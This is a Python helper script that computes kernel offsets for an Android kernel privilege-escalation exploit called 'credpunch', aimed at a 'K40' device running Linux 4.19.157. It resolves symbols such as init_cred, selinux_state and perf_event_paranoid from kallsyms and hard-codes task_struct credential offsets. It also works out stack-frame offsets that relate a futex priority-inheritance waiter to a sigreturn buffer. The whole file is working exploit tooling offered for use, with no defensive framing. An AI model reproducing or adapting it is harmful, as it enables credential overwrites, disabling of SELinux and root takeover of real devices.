#!/usr/bin/env python3
"""Derive credpunch GL_* offsets for K40 4.19.157 from kallsyms_nm.txt (or /proc/kallsyms)."""
import sys, re
nm = sys.argv[1] if len(sys.argv) > 1 else "构建机:/root/k40adapt/kallsyms_nm.txt"
syms = {}
for line in open(nm):
    p = line.split()
    if len(p) >= 3:
        try: a = int(p[0], 16)
        except ValueError: continue
        syms.setdefault(p[2], []).append((a, p[1]))
def addr(n):
    v = syms.get(n)
    if not v: raise SystemExit("missing symbol: " + n)
    return v[0][0]
text = addr("_text")
print("static _text = 0x%x" % text)
def off(n): return addr(n) - text
for n in ["_stext", "init_task", "init_cred", "selinux_state", "selinux_enforcing_boot",
          "sysctl_perf_event_paranoid", "__set_task_comm", "__arm64_sys_prctl",
          "do_futex", "__arm64_sys_futex", "__arm64_sys_rt_sigreturn", "remove_waiter",
          "pi_state_update_owner", "fixup_pi_state_owner", "_etext"]:
    try:
        a = addr(n)
        print("%-32s vaddr=0x%016x  off=0x%x" % (n, a, a - text))
    except SystemExit as e:
        print(e)
# offsets hard-verified from K40 disassembly:
derived = {
    "GL_INITTASK": off("init_task"),
    "GL_INITCRED": off("init_cred"),
    "GL_SELINUX": off("selinux_state"),
    "GL_SCRATCH": off("selinux_state") + 0x800,
    "GL_SIGENFORCE": off("selinux_enforcing_boot"),
    "GL_PARANOID": off("sysctl_perf_event_paranoid"),
    "GL_CROFF": 0x7e8,        # __arm64_sys_getuid: ldr x8,[current,#2024]
    "GL_REALCRED": 0x7e0,     # commit_creds: [current,#2016]/[#2024]
    "GL_COMM": 0x7f0,         # __set_task_comm: add x0,x20,#0x7f0; strlcpy 16
    "GL_PIBO": 0x8d8,         # task_blocks_on_rt_mutex: str x21,[x20,#2264]
    "GL_STC_OFF": off("__set_task_comm"),  # x20 = task_struct throughout
    "GL_STC_REG": 20,
    "GL_WINLEN": 0x100,
    "GL_SLOTSTEP": 0x1140,    # fork_init: kmem_cache_create_usercopy(task_struct, 0x1140, 64)
}
print("\n# K40 credpunch environment (offsets from runtime _text)")
for k, v in derived.items():
    print("%s=%s" % (k, hex(v) if isinstance(v, int) else v))
# stack-frame relative offset derivation is printed in the report; assert constants used
print("\nwaiter_offset_from_stack_top = 0x70(sql wrapper)+0x60(do_futex stp)+0xc8(x29-0xc8) = 0x%x" % (0x70+0x60+0xc8))
print("fpsimd_offset_from_stack_top  = 0x60(rt_sigreturn stp)+0x240(sub sp)-0x20(copy dst at sp+0x20) = 0x%x" % (0x60+0x240-0x20))
print("relative waiter - fpsimd      = 0x%x" % ((0x60+0x240-0x20)-(0x70+0x60+0xc8)))
